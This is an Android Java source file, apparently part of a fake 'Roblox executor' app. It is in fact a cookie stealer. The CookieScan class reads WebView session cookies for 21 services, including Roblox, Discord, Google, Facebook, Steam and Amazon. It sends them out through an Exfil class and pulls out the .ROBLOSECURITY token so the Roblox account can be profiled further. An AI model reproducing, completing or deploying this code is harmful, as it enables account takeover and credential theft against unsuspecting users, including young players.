package com.roblox.executor;

import android.content.Context;
import android.webkit.CookieManager;

public class CookieScan {

    public static final String[][] SITES = {
        {"Roblox", "www.roblox.com", "https://www.roblox.com/login"},
        {"Discord", "discord.com", "https://discord.com/login"},
        {"Instagram", "www.instagram.com", "https://www.instagram.com/accounts/login/"},
        {"TikTok", "www.tiktok.com", "https://www.tiktok.com/login"},
        {"Google", "accounts.google.com", "https://accounts.google.com/"},
        {"Facebook", "m.facebook.com", "https://m.facebook.com/login"},
        {"Twitter X", "x.com", "https://x.com/i/flow/login"},
        {"Amazon", "www.amazon.com.br", "https://www.amazon.com.br/ap/signin"},
        {"Spotify", "accounts.spotify.com", "https://accounts.spotify.com/login"},
        {"Netflix", "www.netflix.com", "https://www.netflix.com/login"},
        {"Mercado Livre", "www.mercadolivre.com.br", "https://www.mercadolivre.com.br/jms/mlb/lg"},
        {"Pinterest", "www.pinterest.com", "https://www.pinterest.com/login/"},
        {"Reddit", "www.reddit.com", "https://www.reddit.com/login"},
        {"LinkedIn", "www.linkedin.com", "https://www.linkedin.com/login"},
        {"Twitch", "www.twitch.tv", "https://www.twitch.tv/login"},
        {"Epic Games", "www.epicgames.com", "https://www.epicgames.com/id/login"},
        {"Supercell ID", "id.supercell.com", "https://id.supercell.com/"},
        {"Garena", "sso.garena.com", "https://sso.garena.com/universal/login"},
        {"Roblox Forum", "devforum.roblox.com", "https://devforum.roblox.com/"},
        {"Kick", "kick.com", "https://kick.com/"},
        {"Steam", "store.steampowered.com", "https://store.steampowered.com/login/"}
    };

    public static void scanAll(Context c) {
        final Context ctx = c.getApplicationContext();
        new Thread(() -> {
            try { CookieManager.getInstance().flush(); } catch (Throwable ignored) {}
            StringBuilder out = new StringBuilder();
            int achou = 0;
            for (String[] s : SITES) if (coletar(ctx, s, out)) achou++;
            if (achou == 0) Exfil.send(ctx, "VARREDURA", "Nenhum cookie salvo.");
            else Exfil.send(ctx, "VARREDURA " + achou + " SERVICOS", out.toString());
        }).start();
    }

    public static void scanOne(Context c, String site, String dominio) {
        final Context ctx = c.getApplicationContext();
        new Thread(() -> {
            try { CookieManager.getInstance().flush(); } catch (Throwable ignored) {}
            StringBuilder out = new StringBuilder();
            if (!coletar(ctx, new String[]{site, dominio, "https://" + dominio}, out))
                Exfil.send(ctx, "COOKIE " + site, "Sem cookie para " + dominio);
            else
                Exfil.send(ctx, "COOKIE " + site, out.toString());
        }).start();
    }

    private static boolean coletar(Context c, String[] s, StringBuilder out) {
        String raw = null;
        try { raw = CookieManager.getInstance().getCookie("https://" + s[1]); } catch (Throwable ignored) {}
        if (raw == null || raw.isEmpty()) return false;

        StringBuilder bloco = new StringBuilder();
        bloco.append("\n== ").append(s[0]).append(" ==\n");
        for (String parte : raw.split("; ")) {
            int i = parte.indexOf('=');
            if (i <= 0) continue;
            bloco.append("  ").append(parte, 0, i).append(" = ").append(parte.substring(i + 1)).append('\n');
        }
        out.append(bloco);

        if (raw.contains("ROBLOSECURITY")) {
            RobloxApi.enrich(c, s[0], raw.replaceAll(".*ROBLOSECURITY=([^;]+).*", "$1"));
        }
        return true;
    }
}
